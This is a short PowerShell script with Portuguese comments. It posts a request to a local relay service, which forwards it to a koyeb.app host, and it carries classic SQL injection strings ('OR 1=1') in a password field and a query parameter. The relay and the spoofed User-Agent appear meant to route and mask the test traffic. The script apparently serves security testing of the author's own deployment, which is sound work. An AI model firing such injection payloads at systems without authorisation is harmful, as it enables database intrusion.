# 1. Definimos a URL do seu Relay (mude para a URL do Koyeb se já estiver no ar)
$relayUrl = "http://localhost:8080/relay"


$jsonInterno = @{
    usuario = "admin"
    senha   = "123' OR 1=1"
} | ConvertTo-Json -Compress


# 2. Criamos o objeto com a instrução da requisição que queremos que o Relay faça
$body = @{
    url     = "https://glorious-charleen-lealcyber-36e30d5e.koyeb.app/abc"
    method  = "POST"
    headers = @{
        "User-Agent" = "mozilla/1.9"
        "X-Research" = "security-audit"
    }
	params  = @{
        "id"    = "1' OR 1=1"
        "debug" = "true"
    }
    body    = $jsonInterno
} | ConvertTo-Json

# 3. Disparamos o Relay
$response = Invoke-RestMethod -Uri $relayUrl -Method Post -Body $body -ContentType "application/json"

# 4. Analisamos o resultado de forma limpa
Write-Host "--- Diagnóstico do Nó ---" -ForegroundColor Cyan
$response.node_info

Write-Host "`n--- Resposta do Alvo ---" -ForegroundColor Green
$response.target_response.status_code
$response.target_response.body